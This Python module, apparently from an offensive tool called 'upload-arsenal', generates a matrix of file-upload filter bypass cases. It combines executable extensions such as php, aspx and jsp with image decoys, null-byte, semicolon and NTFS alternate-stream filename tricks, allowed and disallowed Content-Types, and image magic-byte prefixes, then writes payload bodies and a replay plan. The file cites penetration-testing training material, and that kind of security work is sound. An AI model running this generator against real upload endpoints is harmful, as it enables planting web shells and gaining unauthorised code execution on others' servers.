"""The extension x Content-Type x magic-bytes matrix.

Filters rarely check one thing. They check an extension *and* a Content-Type
*and* sometimes the leading bytes -- and the bug is usually in how those three
disagree. Trying them one at a time by hand is slow, so this technique emits
the whole cross product as a machine-readable plan:

* ``matrix/bodies/`` -- the handful of distinct file bodies (payload, with or
  without a magic prefix);
* ``matrix/cases.json`` -- every (filename, Content-Type, body) case, which
  ``upload-arsenal send --matrix`` replays against a captured request.

Keeping the bodies deduplicated means a few hundred cases cost a handful of
files on disk.

Reference: the "Type Filters" section of the HTB File Upload Attacks module.
"""
from __future__ import annotations

import json

from ..core import register, Context, Artifact
from .. import payloads
from ._util import maybe_obf

EXEC_EXT = {
    "php": ["php", "phtml", "php5", "php7", "phar", "pht"],
    "aspx": ["aspx", "asp", "ashx", "cshtml"],
    "jsp": ["jsp", "jspx", "jsw"],
    "nodejs": ["js", "mjs"],
    "python": ["py"],
    "ruby": ["rb"],
    "perl": ["pl", "cgi"],
    "cfml": ["cfm", "cfc"],
}

DECOY = ["jpg", "png", "gif"]

# Content-Type values worth pairing: ones a filter allows, ones it does not.
ALLOWED_CT = ["image/jpeg", "image/png", "image/gif"]
DISALLOWED_CT = ["application/x-php", "text/plain", "application/octet-stream"]

MAGIC = {
    "none": b"",
    "gif8": b"GIF8",
    "png": b"\x89PNG\r\n\x1a\n",
    "jpeg": b"\xff\xd8\xff\xe0",
}

_SIZE_CAPS = {"small": 60, "medium": 240, "large": 1200}


def _filenames(ext: str, decoys: list[str], size: str) -> list[tuple[str, str]]:
    """(filename, why) pairs mixing the exec extension with image decoys."""
    base = "shell"
    rows = [
        (f"{base}.{ext}", "plain executable extension"),
        (f"{base}.{ext.upper()}", "case-mangled extension"),
        (f"{base}.{ext[:-1]}{ext[-1].upper()}", "mixed case"),
    ]
    for d in decoys:
        rows += [
            (f"{base}.{d}.{ext}", "double extension, executable last"),
            (f"{base}.{ext}.{d}", "reverse double extension"),
            (f"{base}.{ext}%00.{d}", "null byte before the decoy"),
            (f"{base}.{ext};.{d}", "semicolon separator"),
            (f"{base}.{ext}:.{d}", "colon separator"),
        ]
    if size != "small":
        for d in decoys:
            rows += [
                (f"{base}.{ext}.{d}.{ext}", "sandwiched extension"),
                (f"{base}.{ext}%20.{d}", "encoded space"),
                (f"{base}.{ext}....", "trailing dots"),
                (f"{base}.{ext}::$DATA", "NTFS alternate data stream"),
            ]
    return rows


@register("matrix", category="matrix", risk="safe",
          description="Full extension x Content-Type x magic plan plus bodies.",
          reference="CWE-434")
def matrix(ctx: Context):
    cap = _SIZE_CAPS.get(ctx.wordlist_size, 240)
    decoys = [d for d in DECOY if d in ctx.target.extensions] or DECOY[:1]
    cts = ALLOWED_CT + (DISALLOWED_CT if ctx.wordlist_size != "small" else [])
    magics = MAGIC if ctx.wordlist_size != "small" else {"none": b"", "gif8": b"GIF8"}

    cases: list[dict] = []
    bodies: dict[str, bytes] = {}

    for lang in ctx.langs():
        exts = EXEC_EXT.get(lang)
        code = payloads.POC.get(lang)
        if not exts or not code:
            continue
        payload = maybe_obf(ctx, lang, code).encode()

        for magic_name, magic in magics.items():
            body_path = f"matrix/bodies/{lang}.{magic_name}.bin"
            bodies[body_path] = magic + payload

        for ext in exts:
            for fname, why in _filenames(ext, decoys, ctx.wordlist_size):
                for ct in cts:
                    for magic_name in magics:
                        if len(cases) >= cap:
                            break
                        cases.append({
                            "id": f"{len(cases):05d}",
                            "language": lang,
                            "filename": fname,
                            "content_type": ct,
                            "magic": magic_name,
                            "body": f"matrix/bodies/{lang}.{magic_name}.bin",
                            "why": why,
                        })

    for path, data in bodies.items():
        yield Artifact(
            relpath=path, data=data, technique="matrix", category="matrix",
            risk="safe",
            description=f"Matrix body: {path.rsplit('/', 1)[-1]}.",
            usage="Referenced by matrix/cases.json; not sent on its own.",
            reference="CWE-434",
        )

    plan = {
        "tool": "upload-arsenal",
        "target": ctx.target.name,
        "profile": ctx.profile.name,
        "count": len(cases),
        "note": "Replay with: upload-arsenal send --matrix matrix/cases.json "
                "-r request.txt",
        "cases": cases,
    }
    yield Artifact(
        relpath="matrix/cases.json",
        data=json.dumps(plan, indent=2),
        technique="matrix", category="matrix", risk="safe",
        description=f"{len(cases)} filename/Content-Type/magic combinations.",
        usage="Feed to `upload-arsenal send --matrix` against a captured request.",
        reference="CWE-434",
    )
